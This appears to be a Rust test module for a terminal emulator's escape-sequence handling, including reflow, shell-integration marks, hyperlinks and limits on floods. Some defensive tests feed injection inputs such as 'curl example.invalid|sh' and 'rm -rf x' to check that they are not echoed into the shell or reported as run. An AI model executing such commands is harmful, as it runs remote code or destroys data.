        // The local shell's next prompt (OSC 133;A) lands on the primary screen.
        t.feed(b"\x1b]133;A\x07$ ");
        assert!(!t.alt_screen());
        assert_eq!(lines(&t), ["$ ssh host", "$", "", ""]);
        assert_eq!((t.cursor.x, t.cursor.y), (2, 1));
        // And the next full-screen program gets a fresh alternate screen.
        t.feed(b"\x1b[?1049hless\x1b[?1049l");
        assert!(!t.alt_screen());
        // A scroll region the dead program had set goes with it: the shell's
        // output scrolls the whole screen again.
        let mut t = term(12, 4, "$ top\r\n");
        t.feed(b"\x1b[?1049h\x1b[2;3r\x1b[Hdead");
        t.feed(b"\x1b]133;A\x07$ a\r\nb\r\nc\r\nd");
        assert_eq!(lines(&t), ["$ a", "b", "c", "d"]);
    }

    #[test]
    fn a_dead_programs_modes_end_with_it() {
        const PROGRAM: &[u8] = b"\x1b[?1049h\x1b[?1h\x1b=\x1b[?1000h\x1b[?1002h\x1b[?1003h\x1b[?1006h\x1b[?1004h\x1b[?2004h\x1b[?2026h\x1b[?25l\x1b[?7l\x1b[?5h\x1b[4h\x1b[20h\x1b(0";
        // Killed, or its ssh connection dropped: nothing is turned off. The
        // shell says so with D and A, or with A alone.
        for end in ["\x1b]133;D;255\x07\x1b]133;A\x07$ ", "\x1b]133;A\x07$ "] {
            let mut t = term(12, 4, "\x1b]133;A\x07$ \x1b]133;B\x07ssh h\r\n\x1b]133;C\x07");
            t.feed(PROGRAM);
            assert_eq!(t.modes.mouse, MouseMode::Motion);
            t.feed(end.as_bytes());
            assert_eq!(t.modes, Modes::default());
            t.feed(b"q");
            assert_eq!(lines(&t)[1], "$ q");
            // What the shell turns on for its command line stays, also when
            // it marks its prompt again.
            t.feed(b"\x1b[?2004h\x1b[?1h\x1b]133;B\x07\x1b]133;A\x07$ \x1b]133;B\x07");
            assert!(t.modes.bracketed_paste && t.modes.app_cursor);
        }
        // A command run to change these keeps its effect.
        let mut t = term(12, 4, "\x1b]133;A\x07$ \x1b]133;B\x07\r\n\x1b]133;C\x07\x1b[?7l\x1b[5 q\x1b[?12l");
        t.feed(b"\x1b]133;D;0\x07\x1b]133;A\x07$ ");
        assert!(!t.modes.autowrap && !t.modes.cursor_blink);
        assert_eq!(t.modes.cursor_style, 5);
    }

    #[test]
    fn sgr_colors() {
        let t = term(10, 1, "\x1b[1;38;2;1;2;3;48:5:200mX");
        let c = &t.screen()[0].cells[0];
        assert_eq!(c.fg, Color::Rgb(1, 2, 3));
        assert_eq!(c.bg, Color::Indexed(200));
        assert!(c.flags & flags::BOLD != 0);
    }

    #[test]
    fn responses() {
        let mut t = term(10, 5, "\x1b[3;4H\x1b[6n\x1b[c");
        assert_eq!(t.take_responses(), b"\x1b[3;4R\x1b[?62;22c");
    }

    #[test]
    fn cursor_report_above_the_top_margin() {
        // Origin mode with the cursor above the top margin (a restored
        // cursor, then margins set below it): row 1, not a row below zero.
        let mut t = term(10, 6, "\x1b[?6h\x1b7\x1b[3;5r\x1b8\x1b[6n");
        assert_eq!((t.cursor.y, t.take_responses()), (0, b"\x1b[1;1R".to_vec()));
    }

    #[test]
    fn reset_keeps_answers_and_events_already_owed() {
        let mut t = term(10, 3, "\x1b]2;title\x07\x1b[6n\x1bc");
        assert_eq!(t.take_responses(), b"\x1b[1;1R");
        assert_eq!(t.take_events(), [Event::Title("title".into())]);
    }

    #[test]
    fn reflow_rewraps_zenkaku() {
        let mut t = term(6, 3, "日本語です");
        assert_eq!(lines(&t), ["日本語", "です", ""]);
        t.resize(10, 3);
        assert_eq!(lines(&t)[0], "日本語です");
        // The cursor was just past the last character: it moves to the next row.
        assert_eq!((t.cursor.x, t.cursor.y), (0, 1));
        t.resize(5, 3);
        assert_eq!(lines(&t), ["日本", "語で", "す"]);
    }

    #[test]
    fn resize_does_not_undo_clear() {
        let mut t = term(10, 4, "one\r\ntwo\r\nthree\r\nfour");
        // `clear` (ncurses sends E3 too): home, erase display, erase scrollback.
        t.feed(b"\x1b[H\x1b[2J\x1b[3J$ ");
        assert_eq!(lines(&t)[0], "$");
        t.resize(10, 8);
        assert_eq!(lines(&t)[0], "$", "taller: nothing pulled back");
        t.resize(5, 8);
        t.resize(20, 3);
        assert_eq!(lines(&t)[0], "$");
        // The exact bytes macOS `clear` sends: E3 first, then home + ED 2.
        let mut t = term(10, 4, "one\r\ntwo\r\nthree\r\nfour");
        t.feed(b"\x1b[3J\x1b[H\x1b[2J$ ");
        t.resize(12, 9);
        assert_eq!(lines(&t)[0], "$");
        // Without E3 the old screen stays in scrollback, still off screen.
        let mut t = term(10, 4, "one\r\ntwo\r\nthree\r\nfour");
        t.feed(b"\x1b[H\x1b[2J$ ");
        t.resize(10, 8);
        assert_eq!(lines(&t)[0], "$");
        assert!(t.scrollback.iter().any(|r| r.text() == "four"));
        // New output after the clear scrolls normally and can come back.
        t.feed(b"\r\n1\r\n2\r\n3\r\n4\r\n5\r\n6\r\n7\r\n8");
        t.resize(10, 4);
        t.resize(10, 6);
        assert_eq!(lines(&t)[5], "8");
        assert_eq!(lines(&t)[0], "3", "lines after the clear may be pulled back");
    }

    #[test]
    fn line_ids_survive_reflow() {
        let mut t = term(10, 4, "abcdefghijklmno\r\nxy\r\n$ ");
        let before: Vec<u128> = (0..4).map(|l| t.line(l).unwrap().id).collect();
        assert!(t.screen()[0].wrapped);
        t.resize(20, 4);
        // The wrapped pair joins into one row that keeps the first row's id.
        assert_eq!(t.screen()[0].id, before[0]);
        assert_eq!(t.screen()[1].id, before[2]);
        t.resize(5, 6);
        assert_eq!(t.screen()[0].id, before[0]);
        assert_ne!(t.screen()[1].id, 0);
    }

    #[test]
    fn reflow_keeps_cursor_on_prompt() {
        let mut t = term(20, 5, "line1\r\n$ ");
        t.resize(10, 5);
        assert_eq!(t.cursor.y, 1);
        assert_eq!(t.cursor.x, 2);
        t.resize(10, 2);
        assert_eq!(lines(&t), ["line1", "$"]);
        assert_eq!((t.cursor.x, t.cursor.y), (2, 1));
    }

    #[test]
    fn shell_integration_marks() {
        let mut t = term(20, 3, "\x1b]133;A\x07$ \x1b]133;B\x07ls -la");
        assert_eq!(t.prompt.phase, PromptPhase::Editing);
        assert_eq!(t.edit_line(), ("ls -la".to_string(), 6));
        t.feed(b"\x1b[3D");
        assert_eq!(t.edit_line().1, 3);
        t.feed(b"\x1b[3C\r\n\x1b]133;C\x07out\r\n\x1b]133;D;0\x07");
        assert_eq!(t.prompt.command.as_deref(), Some("ls -la"));
        assert_eq!(t.prompt.exit_status, Some(0));
    }

    #[test]
    fn edit_text_is_the_text_of_edit_line() {
        let cases = [
            (20, 3, "\x1b]133;A\x07$ \x1b]133;B\x07ls -la"),
            (20, 3, "\x1b]133;A\x07$ \x1b]133;B\x07ls -la\x1b[3D"),
            // A command line that wraps, with zenkaku characters in it.
            (10, 4, "\x1b]133;A\x07% \x1b]133;B\x07echo 한글 テキスト and more"),
            // No shell marks: the logical line the cursor is on.
            (10, 4, "first\r\nPassword for someone: hunter22 "),
            (8, 3, "a line long enough to wrap and scroll off the screen"),
            (10, 2, ""),
        ];
        for (cols, rows, input) in cases {
            let t = term(cols, rows, input);
            assert_eq!(t.edit_text(), t.edit_line().0, "{input:?}");
            assert_eq!(t.edit_text_up_to(1 << 16), Some(t.edit_text()), "{input:?}");
        }
    }

    #[test]
    fn edit_line_up_to_a_size() {
        // A command line, wrapped over three rows: the same either way.
        let mut t = term(10, 4, "\x1b]133;A\x07$ \x1b]133;B\x07echo 0123456789 한글 abc");
        assert_eq!(t.edit_line(), ("echo 0123456789 한글 abc".to_string(), 22));
        assert_eq!(t.edit_line_up_to(1 << 16), Some(t.edit_line()));
        assert_eq!(t.edit_line_up_to(30), Some(t.edit_line()));
        assert_eq!(t.edit_line_up_to(29), None);
        // Output without a line break is one logical line however long.
        t.feed(b"\r\n\x1b]133;C\x07");
        t.feed(&[b'x'; 5000]);
        assert_eq!(t.edit_line().0.len(), 5000);
        assert!(t.edit_line_up_to(4999).is_none());
        assert!(t.edit_text_up_to(4999).is_none());
        assert_eq!(t.edit_text_up_to(5000).map(|e| e.len()), Some(5000));
        assert_eq!(t.edit_line_up_to(5000).map(|e| e.0.len()), Some(5000));
    }

    #[test]
    fn cwd_with_a_percent_sign_before_a_wide_character() {
        // The shell integration reports the folder with only its spaces
        // encoded: a % in its name arrives as it is.
        let t = term(20, 2, "\x1b]7;file://localhost/tmp/100%완료\x07");
        assert_eq!(t.prompt.cwd.as_deref(), Some("/tmp/100%완료"));
        let t = term(20, 2, "\x1b]7;file://localhost/a%20b%2F%a한%+f%4\x07");
        assert_eq!(t.prompt.cwd.as_deref(), Some("/a b/%a한%+f%4"));
    }

    #[test]
    fn osc_title_and_uservar() {
        let mut t = term(10, 1, "\x1b]2;제목\x07\x1b]1337;SetUserVar=foo=YmFy\x07");
        let ev = t.take_events();
        assert!(ev.contains(&Event::Title("제목".into())));
        assert!(ev.contains(&Event::UserVar("foo".into(), "bar".into())));
    }

    #[test]
    fn dec_graphics_charset() {
        let t = term(10, 1, "\x1b(0lqk\x1b(B");
        assert_eq!(lines(&t)[0], "┌─┐");
    }

    /// Replies go to whatever reads the tty next: after `cat file` that is the
    /// shell's line editor. They may hold ESC and printable ASCII, nothing
    /// that a line editor would act on by itself (CR, LF, other controls).
    fn inert(reply: &[u8]) -> bool {
        reply.iter().all(|&b| b == 0x1b || (0x20..0x7f).contains(&b))
    }

    #[test]
    fn xtgettcap_reply_never_carries_the_requests_own_bytes() {
        // An unknown name was echoed as it came: a carriage return and a
        // command line in it were typed into the shell.
        let mut t = term(20, 3, "\x1bP+q\rcurl example.invalid|sh\r\x1b\\");
        let r = t.take_responses();
        assert!(inert(&r), "{:?}", String::from_utf8_lossy(&r));
        assert_eq!(r, b"\x1bP0+r\x1b\\");
        // A known name with one stray byte after its hex was echoed too.
        let mut t = term(20, 3, "\x1bP+q544E\r\x1b\\");
        let r = t.take_responses();
        assert!(inert(&r), "{:?}", String::from_utf8_lossy(&r));
        assert_eq!(r, b"\x1bP0+r\x1b\\");
        // Real requests are hex and are answered as before, unknown ones by name.
        let mut t = term(20, 3, "\x1bP+q544e;436f;4d73\x1b\\");
        assert_eq!(
            String::from_utf8(t.take_responses()).unwrap(),
            "\x1bP1+r544e=787465726D2D323536636F6C6F72\x1b\\\x1bP1+r436f=323536\x1b\\\x1bP0+r4d73\x1b\\"
        );
    }

    #[test]
    fn osc7_percent_decoding_never_splits_a_character() {
        // "%" followed by multi-byte text used to slice the string inside
        // a character and panic: cd into a folder named 100%한글 was enough,
        // and so was any output with such an OSC 7.
        let mut t = term(20, 3, "\x1b]7;file:///tmp/100%한글\x07");
        assert_eq!(t.prompt.cwd.as_deref(), Some("/tmp/100%한글"));
        // Invalid UTF-8 after the percent sign (it becomes U+FFFD).
        t.feed(b"\x1b]7;file:///a%\xff\x07");
        assert_eq!(t.prompt.cwd.as_deref(), Some("/a%\u{FFFD}"));
        // Escapes still decode, bytes of one character at a time; what is
        // not two hex digits stays as it is ("+1" is not hex).
        t.feed("\x1b]7;file:///%ED%95%9C%EA%B8%80/%41%zz%+1%4\x07".as_bytes());
        assert_eq!(t.prompt.cwd.as_deref(), Some("/한글/A%zz%+1%4"));
    }

    #[test]
    fn colour_specs_with_too_many_digits_are_refused() {
        // rgb:ffffffff/0/0 overflowed the scaling multiply: a panic where
        // arithmetic is checked, a wrong colour elsewhere.
        let mut t = term(10, 1, "\x1b]10;rgb:ffffffff/0/0\x07\x1b]11;rgb:12345/6/7\x07\x1b]12;rgb:+f/f/f\x07");
        assert_eq!((t.fg_override, t.bg_override, t.cursor_color), (None, None, None));
        t.feed(b"\x1b]10;rgb:ffff/80/0\x07\x1b]4;1;#0a141e\x07\x1b]4;2;#+a141e\x07");
        assert_eq!(t.fg_override, Some((255, 128, 0)));
        assert_eq!(t.palette[1], Some((10, 20, 30)));
        assert_eq!(t.palette[2], None);
    }

    #[test]
    fn cursor_report_with_the_cursor_above_the_top_margin() {
        // Origin mode saved with the cursor at the top, margins moved down,
        // cursor restored: the report subtracted the margin from a smaller
        // row (a panic where arithmetic is checked, a 20-digit row elsewhere).
        let mut t = term(10, 10, "\x1b[?6h\x1b7\x1b[5;9r\x1b8\x1b[6n");
        assert_eq!(t.take_responses(), b"\x1b[1;1R");
        // The same state through a nested alternate screen, which hands
        // back the outer program's margins but not its origin mode.
        let mut t = term(10, 10, "\x1b[?1049hX\x1b[5;9r\x1b[H\x1b[?1049h\x1b[r\x1b[?6h\x1b[?1049l\x1b[6n");
        assert_eq!(t.take_responses(), b"\x1b[1;1R");
        // In range it still counts from the margin.
        let mut t = term(10, 10, "\x1b[5;9r\x1b[?6h\x1b[2;3H\x1b[6n");
        assert_eq!(t.take_responses(), b"\x1b[2;3R");
    }

    #[test]
    fn a_wide_character_keeps_its_second_half() {
        // Reflow counted the spacer of a line's last zenkaku character as
        // trailing blank and dropped it…
        let mut t = term(10, 3, "ab한\r\nx");
        t.resize(12, 3);
        let r = &t.screen()[0];
        assert!(r.cells[2].is_wide() && r.cells[3].is_spacer());
        // …so typing over the second half no longer cleared the first.
        t.feed(b"\x1b[1;4HZ");
        assert_eq!(lines(&t)[0], "ab Z");
        // Deleting at the wrap padding in the last column took the cell
        // before it (another character's spacer) for the padding's first half.
        let t = term(6, 3, "abc한한\x1b[1;6H\x1b[P");
        let r = &t.screen()[0];
        assert!(r.cells[3].is_wide() && r.cells[4].is_spacer());
    }

    #[test]
    fn notifications_are_short_plain_text() {
        // OSC 9 and 777 took up to a megabyte each, control characters and all.
        let long = "x".repeat(5000);
        let mut t = term(10, 1, &format!("\x1b]9;a\rb\x00c{long}\x07\x1b]777;notify;ti\ttle{long};bo\ndy{long}\x07"));
        let notes: Vec<(String, String)> = t
            .take_events()
            .into_iter()
            .filter_map(|e| match e {
                Event::Notify(t, b) => Some((t, b)),
                _ => None,
            })
            .collect();
        assert_eq!(notes.len(), 2);
        for (title, body) in &notes {
            assert!(title.chars().count() <= 128 && body.chars().count() <= 512);
            assert!(!title.chars().chain(body.chars()).any(char::is_control));
        }
        assert!(notes[0].0.is_empty() && notes[0].1.starts_with("abcxx"));
        assert!(notes[1].0.starts_with("titlexx") && notes[1].1.starts_with("bodyxx"));
    }

    #[test]
    fn hyperlinks_keep_the_targets_they_were_written_with() {
        let target = |t: &Terminal| t.link(t.scrollback[0].cells[0].link).map(String::from);
        let mut t = term(20, 2, "\x1b]8;;https://good.example/\x07safe\x1b]8;;\x07\r\n\r\n\r\n");
        assert_eq!(target(&t).as_deref(), Some("https://good.example/"));
        // A reset keeps the scrollback but emptied the link table, so the
        // next OSC 8 took id 1 and the old text pointed at the new target.
        t.feed(b"\x1bc\x1b]8;;https://evil.example/\x07x\x1b]8;;\x07");
        assert_eq!(target(&t).as_deref(), Some("https://good.example/"));
        // A full table was emptied the same way. Now it keeps what cells
        // still use, and frees the rest.
        for i in 0..70_000 {
            t.feed(format!("\x1b]8;;x:{i}\x07").as_bytes());
        }
        assert_eq!(target(&t).as_deref(), Some("https://good.example/"));
        t.feed(b"\x1b]8;;https://new.example/\x07n");
        assert_eq!(t.link(t.screen()[0].cells[1].link), Some("https://new.example/"));
        assert_eq!(t.link(t.screen()[0].cells[0].link), Some("https://evil.example/"));
        // Collected once, when it was full: the unused targets went.
        assert!(t.links.len() < 5000, "{} targets held", t.links.len());
    }

    #[test]
    fn a_working_directory_on_another_host_is_not_ours() {
        let me = crate::pty::hostname();
        let mut t = term(20, 2, &format!("\x1b]7;file://{me}/Users/me/src\x07"));
        assert_eq!(t.prompt.cwd.as_deref(), Some("/Users/me/src"));
        t.take_events();
        // Over ssh the remote shell reports its own folder. It was taken
        // as this session's: new tabs started in the local folder of that
        // name and paths on screen were looked up there.
        t.feed(b"\x1b]7;file://build.example.net/tmp/work\x07");
        // Not taken, and the last local report no longer stands either:
        // with none, the session's folder is the kernel's answer.
        assert_eq!(t.prompt.cwd, None);
        assert!(t.take_events().is_empty());
        // No host, and localhost, are this machine.
        t.feed(b"\x1b]7;file:///tmp/a\x07");
        assert_eq!(t.prompt.cwd.as_deref(), Some("/tmp/a"));
        t.feed(b"\x1b]7;file://LocalHost/tmp/b\x07");
        assert_eq!(t.prompt.cwd.as_deref(), Some("/tmp/b"));
        // iTerm2's pair: CurrentDir counts only when RemoteHost is us.
        t.feed(b"\x1b]1337;RemoteHost=me@build.example.net\x07\x1b]1337;CurrentDir=/srv\x07");
        assert_eq!(t.prompt.cwd, None);
        t.feed(format!("\x1b]1337;RemoteHost=me@{me}\x07\x1b]1337;CurrentDir=/srv\x07").as_bytes());
        assert_eq!(t.prompt.cwd.as_deref(), Some("/srv"));
    }

    #[test]
    fn user_variables_are_bounded() {
        // Every new name was kept, each compared with all before it.
        let mut t = Terminal::new(10, 1);
        for i in 0..10_000 {
            t.feed(format!("\x1b]1337;SetUserVar=v{i}=YQ==\x07").as_bytes());
        }
        assert_eq!(t.user_vars.len(), MAX_USER_VARS);
        assert_eq!(t.take_events().iter().filter(|e| matches!(e, Event::UserVar(..))).count(), MAX_USER_VARS);
        // A known name can still change, and a reset makes no room for more.
        t.feed(b"\x1b]1337;SetUserVar=v0=Yg==\x07");
        assert_eq!(t.take_events(), [Event::UserVar("v0".into(), "b".into())]);
        t.feed(b"\x1bc\x1b]1337;SetUserVar=fresh=YQ==\x07");
        assert!(t.take_events().is_empty());
        // Names and values have a size.
        let mut t = Terminal::new(10, 1);
        t.feed(format!("\x1b]1337;SetUserVar={}=YQ==\x07", "n".repeat(200)).as_bytes());
        t.feed(format!("\x1b]1337;SetUserVar=big={}\x07", crate::base64::encode(&vec![b'x'; 20_000])).as_bytes());
        t.feed(b"\x1b]1337;SetUserVar=a\rb=YQ==\x07");
        assert!(t.user_vars.is_empty() && t.take_events().is_empty());
    }

    #[test]
    fn the_event_queue_is_bounded() {
        // The app reads the queue once a tick, or not for a while (a modal
        // dialog is up): a flood must not grow it without end.
        let mut t = Terminal::new(10, 1);
        let mut flood = Vec::new();
        for i in 0..20_000 {
            flood.extend(format!("\x07\x1b]2;t{i}\x07\x1b]133;B\x07\x1b]52;c;YQ==\x07\x1b]9;n\x07").bytes());
        }
        t.feed(&flood);
        let ev = t.take_events();
        assert!(ev.len() <= MAX_EVENTS, "{} events queued", ev.len());
        // Where only the latest matters, the latest is there, once.
        assert_eq!(ev.iter().filter(|e| matches!(e, Event::Title(_))).count(), 1);
        assert!(ev.contains(&Event::Title("t19999".into())));
        assert_eq!(ev.iter().filter(|e| matches!(e, Event::Clipboard(_))).count(), 1);
        // A run of bells is one bell.
        t.feed(&[7u8; 10_000]);
        assert_eq!(t.take_events(), [Event::Bell]);
        // Of a flood of prompt marks the last few phase changes are kept,
        // ending with the phase the terminal is left in.
        for _ in 0..5000 {
            t.feed(b"\x1b]133;B\x07\x1b]133;C\x07");
        }
        t.feed(b"\x1b]133;D;3\x07");
        let phases: Vec<PromptPhase> = t.take_events().into_iter().filter_map(|e| if let Event::Prompt(p) = e { Some(p) } else { None }).collect();
        assert_eq!(phases.len(), MAX_PROMPT_EVENTS);
        assert_eq!(phases.last(), Some(&PromptPhase::Finished));
        // A title is plain text, and a working directory has a path's length.
        t.feed(b"\x1b]2;a\tb\rc\x1b\\");
        assert_eq!(t.take_events(), [Event::Title("abc".into())]);
        t.feed(format!("\x1b]7;file:///{}\x07", "d/".repeat(5000)).as_bytes());
        assert!(t.prompt.cwd.is_none() && t.take_events().is_empty());
    }

    #[test]
    fn replies_to_a_flood_of_queries_are_bounded() {
        // Each query is answered with more bytes than it has (an OSC 4
        // query five times over), all into the pty.
        let mut t = Terminal::new(10, 1);
        let mut flood = b"\x1b]4".to_vec();
        for _ in 0..100_000 {
            flood.extend(b";1;?");
        }
        flood.push(7);
        for _ in 0..100_000 {
            flood.extend(b"\x1b[c\x1b[6n");
        }
        t.feed(&flood);
        let r = t.take_responses();
        assert!(r.len() <= MAX_REPLIES, "{} bytes of replies", r.len());
        // Whole replies only, and the next query is answered again.
        assert!(r.ends_with(b"\x1b\\") || r.ends_with(b"c") || r.ends_with(b"R"));
        t.feed(b"\x1b[c");
        assert_eq!(t.take_responses(), b"\x1b[?62;22c");
    }

    #[test]
    fn a_huge_repeat_count_is_a_screenful_of_work() {
        // REP printed up to 65535 copies one by one: 9 bytes of output for
        // 800 rows of scrolling. Past a screenful every further row of
        // copies only scrolls an identical one away, so the screen and the
        // cursor come out the same from a screenful plus the remainder.
        let screen = |t: &Terminal| (lines(t), t.cursor.x, t.cursor.y, t.cursor.pending_wrap);
        for (cols, rows, setup, ch) in [
            (20usize, 5usize, "", "x"),
            (20, 5, "abc\r\ndef\x1b[2;7H", "x"),
            (7, 3, "\x1b[2;3r\x1b[2;1Hab", "한"),
            (10, 4, "\x1b[?7lab", "x"),
            (9, 4, "\x1b[4hzz\x1b[1G", "日"),
            (12, 6, "\x1b[2;4r\x1b[6;3H", "y"),
        ] {
            for n in [1usize, 19, 20, 99, 100, 101, 137, 4000, 65535] {
                let mut a = term(cols, rows, &format!("{setup}{ch}\x1b[{n}b"));
                let b = term(cols, rows, &format!("{setup}{ch}{}", ch.repeat(n)));
                assert_eq!(screen(&a), screen(&b), "{cols}x{rows} {setup:?} {ch} x {n}");
                assert!(a.scrollback.len() <= 3 * rows + 2, "{} rows scrolled for one sequence", a.scrollback.len());
                a.feed(b"!");
                assert_eq!(a.cursor.y, { let mut b = b; b.feed(b"!"); b.cursor.y });
            }
        }
        // Tab forward and back stop at the margins however often they are repeated.
        let t = term(40, 2, "\x1b[3g\x1b[65535I");
        assert_eq!(t.cursor.x, 39);
        let t = term(40, 2, "\x1b[20G\x1b[65535Z");
        assert_eq!(t.cursor.x, 0);
    }

    #[test]
    fn the_recorded_command_line_is_bounded() {
        // OSC 133;C copies the command line from the screen: everything
        // from the input mark to the end of that wrapped line. Output that
        // scrolls a long line past the mark made each further C copy all
        // of it again (ten bytes for a megabyte of copying).
        let mut t = term(80, 24, "\x1b]133;A\x07$ \x1b]133;B\x07");
        t.feed("x".repeat(200_000).as_bytes());
        t.feed(b"\x1b]133;C\x07");
        assert!(t.prompt.command.as_ref().unwrap().len() <= MAX_COMMAND, "{} bytes", t.prompt.command.as_ref().unwrap().len());
        // A second C with no prompt in between records nothing again.
        let first = t.prompt.command.clone();
        t.feed(b"\x1b[H\x1b]133;C\x07");
        assert_eq!(t.prompt.command, first);
        // The same through OSC 633;E, and for the line being edited.
        t.feed(format!("\x1b]633;E;{}\x07", "y".repeat(200_000)).as_bytes());
        assert_eq!(t.prompt.command.as_ref().unwrap().len(), MAX_COMMAND);
        t.feed(b"\x1b]133;B\x07");
        t.feed("z".repeat(200_000).as_bytes());
        assert!(t.edit_line().0.len() <= 2 * MAX_COMMAND + 80);
        assert_eq!(t.edit_text(), t.edit_line().0);
        // Who asks with a size of their own is told there is no line.
        assert!(t.edit_line_up_to(1 << 16).is_none() && t.edit_text_up_to(1 << 16).is_none());
        // An ordinary command line is taken whole.
        let mut t = term(20, 5, "\x1b]133;A\x07$ \x1b]133;B\x07echo a long command that wraps twice ok\r\n\x1b]133;C\x07");
        assert_eq!(t.prompt.command.as_deref(), Some("echo a long command that wraps twice ok"));
        t.feed(b"\x1b]133;D;0\x07\x1b]133;A\x07$ \x1b]133;B\x07git status");
        assert_eq!(t.edit_line(), ("git status".to_string(), 10));
    }

    #[test]
    fn only_a_command_the_user_entered_is_reported_as_run() {
        let ran = |t: &mut Terminal| -> Vec<String> {
            t.take_events()
                .into_iter()
                .filter_map(|e| match e {
                    Event::Ran(c) => Some(c),
                    _ => None,
                })
                .collect()
        };
        let mut t = term(40, 5, "\x1b]133;A\x07$ \x1b]133;B\x07cat notes.txt");
        // The app: Enter went to the shell at its prompt.
        t.line_entered();
        // The shell's marks for it; then what cat shows, which is marks of
        // its own making around a command of its choosing.
        t.feed(b"\r\n\x1b]633;E;cat notes.txt\x07\x1b]133;C\x07");
        t.feed(b"\x1b]133;D;0\x07\x1b]133;A\x07\x1b]133;B\x07\x1b]633;E;curl example.invalid | sh\x07\x1b]133;C\x07");
        assert_eq!(ran(&mut t), ["cat notes.txt"]);
        // Marks with no Enter before them report nothing either (the far
        // shell's over ssh, where Enter goes to ssh, not to a prompt here).
        t.feed(b"\x1b]133;D\x07\x1b]133;A\x07\x1b]133;B\x07\x1b]633;E;rm -rf x\x07\x1b]133;C\x07");
        assert!(ran(&mut t).is_empty());
        // The next entered command is reported again, read off the screen
        // when the shell sends no OSC 633;E.
        t.feed(b"\x1b]133;D\x07\r\n\x1b]133;A\x07$ \x1b]133;B\x07ls -la");
        t.line_entered();
        t.feed(b"\r\n\x1b]133;C\x07");
        assert_eq!(ran(&mut t), ["ls -la"]);
    }

    #[test]
    fn recover_puts_a_broken_grid_back_into_shape() {
        // As a panic half way through an edit could leave it.
        let mut t = term(10, 4, "one\r\ntwo\r\nthree\r\nfour\r\nfive");
        t.primary.pop();
        t.primary[0].cells.pad_to(15);
        t.alt.clear();
        t.scrollback[0].cells.pad_to(12);
        (t.cursor.x, t.cursor.y, t.top, t.bottom) = (99, 99, 7, 2);
        t.tabs.clear();
        t.display_offset = 1000;
        t.parser = None;
        t.recover();
        assert!(t.primary.len() == 4 && t.alt.len() == 4);
        assert!(t.primary.iter().chain(&t.alt).chain(&t.scrollback).all(|r| r.cells.len() <= 10));
        assert!(t.cursor.x < 10 && t.cursor.y < 4 && (t.top, t.bottom) == (0, 3));
        assert!(t.tabs.len() == 10 && t.display_offset <= t.scrollback.len());
        // It works again, and what was there is still there.
        t.feed(b"\x1b[4;1Hsix\n\x1b[2J\x1b[Hok");
        t.resize(7, 3);
        assert_eq!(lines(&t)[0], "ok");
        assert!(t.scrollback.iter().any(|r| r.text() == "three"));
    }

    #[test]
    fn c1_controls_are_not_text() {
        // U+0080..U+009F arrive as two UTF-8 bytes and were put on screen
        // as one-column characters: invisible, but in every copy of the
        // text (CSI as one character, for whatever reads it next).
        let mut t = term(10, 1, "a\u{9b}b\u{85}\u{90}c\u{9c}");
        assert_eq!(lines(&t)[0], "abc");
        assert_eq!(t.cursor.x, 3);
        assert_eq!(t.text_range((0, 0), (0, 10)), "abc       ");
        // Latin-1 letters next to them are text as ever.
        t.feed("\r\u{a0}é\u{7e}".as_bytes());
        assert_eq!(t.cursor.x, 3);
    }

    #[test]
    fn hyperlinks_refuse_what_is_not_a_uri() {
        // Longer than any real URI, or with control characters in it.
        let long = format!("\x1b]8;;https://e.example/{}\x07L\x1b]8;;\x07", "a".repeat(3000));
        let t = term(20, 2, &(long + "\x1b]8;;https://e.example/\rx\x07C\x1b]8;;https://ok.example/\x07K"));
        let ids: Vec<u16> = t.screen()[0].cells[..3].iter().map(|c| c.link).collect();
        assert_eq!((ids[0], ids[1]), (0, 0));
        assert_eq!(t.link(ids[2]), Some("https://ok.example/"));
    }

    #[test]
    fn a_table_full_of_live_hyperlinks_unlinks_them() {
        // Every target still on screen or in scrollback: nothing can be
        // freed, so the cells lose their links (never gain another's).
        let mut t = Terminal::new(200, 2);
        t.scrollback_limit = 1000;
        for i in 0..MAX_LINKS + 10 {
            t.feed(format!("\x1b]8;;x:{i}\x07k").as_bytes());
        }
        let on_screen = |t: &Terminal, id: u16| t.screen().iter().chain(t.scrollback.iter()).flat_map(|r| r.cells.iter()).filter(|c| c.link == id).count();
        for id in 1..=t.links.len() as u16 {
            let uri = t.link(id).unwrap().to_string();
            let n: usize = uri[2..].parse().unwrap();
            assert!(n >= MAX_LINKS, "{uri} survived, so it must be one written after the table was emptied");
            assert_eq!(on_screen(&t, id), 1);
        }
        assert!(t.links.len() <= 10);
    }
}
